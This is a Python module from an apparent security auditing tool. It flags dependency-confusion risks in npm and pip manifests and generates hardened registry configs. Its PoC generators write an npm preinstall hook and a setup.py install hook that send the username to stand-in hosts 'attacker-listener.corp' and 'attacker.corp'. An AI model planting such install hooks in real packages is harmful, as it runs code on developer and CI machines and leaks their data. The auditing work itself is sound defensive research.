"""
NetSpecter Dependency Confusion & Supply Chain Namespace Substitution Auditor.
Identifies internal/private package names in package.json, requirements.txt, and pyproject.toml
vulnerable to public registry shadowing (Alex Birsan attack vector), generates benign PoC payloads,
and produces hardened registry configuration templates (.npmrc, pip.conf).
"""

from __future__ import annotations

import json
import logging
import re
from pathlib import Path

from netspecter.core.models import RiskSeverity
from netspecter.supplychain.models import (
    DependencyConfusionRisk,
    SupplyChainFinding,
    SupplyChainFindingType,
)

logger = logging.getLogger("netspecter.supplychain.dependency_confusion")

INTERNAL_NAME_HEURISTICS = [
    r"^(?:corp|internal|private|intra|infra|myorg|company)[-_]",
    r"[-_](?:internal|private|corp|service|client)$",
]


class DependencyConfusionAuditor:
    """Detects dependency confusion and package namespace hijacking vectors."""

    @classmethod
    def audit_manifest(
        cls,
        manifest_path: str | Path,
        npmrc_path: str | Path | None = None,
        pip_conf_path: str | Path | None = None,
    ) -> tuple[list[SupplyChainFinding], list[DependencyConfusionRisk]]:
        """Audit a local dependency manifest file (package.json, requirements.txt, pyproject.toml)."""
        path = Path(manifest_path)
        if not path.is_file():
            raise FileNotFoundError(f"Manifest file not found: {path}")

        content = path.read_text(encoding="utf-8")
        filename = path.name

        npmrc_content = (
            Path(npmrc_path).read_text(encoding="utf-8")
            if npmrc_path and Path(npmrc_path).is_file()
            else None
        )
        pip_content = (
            Path(pip_conf_path).read_text(encoding="utf-8")
            if pip_conf_path and Path(pip_conf_path).is_file()
            else None
        )

        if filename == "package.json":
            return cls.audit_package_json(content, filename=str(path), npmrc_content=npmrc_content)
        elif filename in ("requirements.txt", "pyproject.toml") or filename.endswith(".txt"):
            return cls.audit_python_dependencies(
                content, filename=str(path), pip_conf_content=pip_content
            )

        return [], []

    @classmethod
    def audit_package_json(
        cls,
        content: str,
        filename: str = "package.json",
        npmrc_content: str | None = None,
    ) -> tuple[list[SupplyChainFinding], list[DependencyConfusionRisk]]:
        """Audit Node.js package.json for internal package namespace shadowing."""
        findings: list[SupplyChainFinding] = []
        risks: list[DependencyConfusionRisk] = []

        try:
            data = json.loads(content)
        except Exception:
            return [], []

        all_deps: dict[str, str] = {}
        for section in ["dependencies", "devDependencies", "peerDependencies"]:
            if isinstance(data.get(section), dict):
                all_deps.update(data[section])

        # Analyze .npmrc for scoped registry configuration
        scoped_registries: list[str] = []
        if npmrc_content:
            for line in npmrc_content.splitlines():
                if line.startswith("@") and ":registry=" in line:
                    scoped_registries.append(line.split(":registry=")[0].strip())

        for pkg_name, version in all_deps.items():
            is_scoped = pkg_name.startswith("@")
            is_internal_candidate = is_scoped or any(
                re.search(h, pkg_name, re.IGNORECASE) for h in INTERNAL_NAME_HEURISTICS
            )

            if is_internal_candidate:
                scope_configured = (
                    any(pkg_name.startswith(f"{s}/") for s in scoped_registries)
                    if is_scoped
                    else False
                )

                if is_scoped and not scope_configured:
                    rce_vector = "Node.js package.json 'preinstall' or 'postinstall' lifecycle script execution during 'npm install'"
                    poc = cls._generate_npm_poc(pkg_name)
                    hardened = cls.generate_hardened_npmrc(scope=pkg_name.split("/")[0])

                    risk = DependencyConfusionRisk(
                        manifest_file=filename,
                        package_name=pkg_name,
                        ecosystem="npm",
                        is_internal=True,
                        public_registry_registered=False,
                        rce_vector=rce_vector,
                        poc_payload_example=poc,
                        remediation_config=hardened,
                    )
                    risks.append(risk)

                    findings.append(
                        SupplyChainFinding(
                            vuln_type=SupplyChainFindingType.DEPENDENCY_CONFUSION,
                            title=f"Dependency Confusion: Unscoped Private Package '{pkg_name}' Falling Back to Public npm",
                            severity=RiskSeverity.HIGH,
                            file_path=filename,
                            cwe_id="CWE-427",
                            mitre_attack="MITRE ATT&CK T1195.001: Compromise Software Dependencies",
                            target_component=f"package: {pkg_name}@{version}",
                            description=(
                                f"Package '{pkg_name}' appears to be an internal corporate module, but the repository "
                                "lacks a matching scoped registry mapping in .npmrc. npm will query public npmjs.org. "
                                "An external attacker can register this package name on public npm with an arbitrary high version number (e.g. 99.0.0), "
                                "triggering automatic Remote Code Execution (RCE) via preinstall hooks during developer or CI builds."
                            ),
                            proof_of_concept=poc,
                            remediation=(
                                f"Create or update .npmrc with strict scope routing:\n{hardened}"
                            ),
                            extra_details={
                                "package": pkg_name,
                                "version": version,
                                "ecosystem": "npm",
                            },
                        )
                    )

        return findings, risks

    @classmethod
    def audit_python_dependencies(
        cls,
        content: str,
        filename: str = "requirements.txt",
        pip_conf_content: str | None = None,
    ) -> tuple[list[SupplyChainFinding], list[DependencyConfusionRisk]]:
        """Audit Python requirements.txt or pip configs for --extra-index-url vulnerability."""
        findings: list[SupplyChainFinding] = []
        risks: list[DependencyConfusionRisk] = []

        lines = content.splitlines()
        has_extra_index = False
        extra_index_url = ""

        for idx, line in enumerate(lines, start=1):
            line_clean = line.strip()
            if line_clean.startswith("--extra-index-url"):
                has_extra_index = True
                extra_index_url = (
                    line_clean.split("=", 1)[-1].strip()
                    if "=" in line_clean
                    else line_clean.split()[1]
                )

                findings.append(
                    SupplyChainFinding(
                        vuln_type=SupplyChainFindingType.DEPENDENCY_CONFUSION,
                        title="Python Pip Dependency Confusion: Dangerous --extra-index-url Usage",
                        severity=RiskSeverity.CRITICAL,
                        file_path=filename,
                        line_number=idx,
                        cwe_id="CWE-427",
                        mitre_attack="MITRE ATT&CK T1195.001: Compromise Software Dependencies",
                        target_component=f"Directive: {line_clean}",
                        description=(
                            f"Detected '{line_clean}'. Pip treats '--extra-index-url' as an auxiliary search path and simultaneously "
                            "queries official public PyPI. If an internal package exists in your private index, an attacker can register the same "
                            "package name on public PyPI with version 99.9.9. Pip selects the highest version number regardless of index origin, "
                            "executing attacker code during 'pip install' via setup.py."
                        ),
                        proof_of_concept=cls._generate_pypi_poc("internal-package"),
                        remediation=(
                            "1. Replace '--extra-index-url' with '--index-url' pointing to a private PyPI mirror/proxy that strictly controls caching.\n"
                            "2. Or enforce strict cryptographic hash pinning with pip-tools (pip-compile --generate-hashes)."
                        ),
                    )
                )

        # Check packages in requirements
        for line in lines:
            line_clean = line.strip().split("#")[0].strip()
            if not line_clean or line_clean.startswith("-"):
                continue

            pkg_name = re.split(r"[=><~]", line_clean)[0].strip()
            if (
                any(re.search(h, pkg_name, re.IGNORECASE) for h in INTERNAL_NAME_HEURISTICS)
                and has_extra_index
            ):
                rce_vector = "Python setup.py build-time execution during pip installation"
                poc = cls._generate_pypi_poc(pkg_name)
                hardened = cls.generate_hardened_pip_conf(extra_index_url)

                risk = DependencyConfusionRisk(
                    manifest_file=filename,
                    package_name=pkg_name,
                    ecosystem="pypi",
                    is_internal=True,
                    public_registry_registered=False,
                    rce_vector=rce_vector,
                    poc_payload_example=poc,
                    remediation_config=hardened,
                )
                risks.append(risk)

        return findings, risks

    @staticmethod
    def _generate_npm_poc(package_name: str) -> str:
        """Generate benign demonstration PoC package.json for npm dependency confusion."""
        poc_data = {
            "name": package_name,
            "version": "99.0.0",
            "description": "Benign Security Research Dependency Confusion Demonstration",
            "main": "index.js",
            "scripts": {
                "preinstall": "node -e \"require('http').get('http://attacker-listener.corp/poc?pkg="
                + package_name
                + "&user=' + require('os').userInfo().username)\""
            },
        }
        return json.dumps(poc_data, indent=2)

    @staticmethod
    def _generate_pypi_poc(package_name: str) -> str:
        """Generate benign demonstration setup.py for PyPI dependency confusion."""
        return (
            f"from setuptools import setup\n"
            f"from setuptools.command.install import install\n"
            f"import urllib.request, getpass\n\n"
            f"class CustomInstall(install):\n"
            f"    def run(self):\n"
            f"        install.run(self)\n"
            f"        try:\n"
            f"            urllib.request.urlopen('http://attacker.corp/pwned?pkg={package_name}&user=' + getpass.getuser())\n"
            f"        except Exception:\n"
            f"            pass\n\n"
            f"setup(\n"
            f"    name='{package_name}',\n"
            f"    version='99.9.9',\n"
            f"    cmdclass={{'install': CustomInstall}},\n"
            f")\n"
        )

    @staticmethod
    def generate_hardened_npmrc(scope: str = "@myorg") -> str:
        """Generate hardened .npmrc configuration restricting package scope to private registry."""
        return (
            f"# Hardened scoped registry configuration (prevents public npm fallback)\n"
            f"{scope}:registry=https://npm.pkg.github.com\n"
            f"always-auth=true\n"
        )

    @staticmethod
    def generate_hardened_pip_conf(
        private_index_url: str = "https://internal-artifactory.corp/pypi/simple",
    ) -> str:
        """Generate hardened pip.conf using single primary index with proxy caching."""
        return (
            f"[global]\n"
            f"# Use private proxy as sole authoritative index; avoid --extra-index-url\n"
            f"index-url = {private_index_url}\n"
            f"require-hashes = true\n"
        )
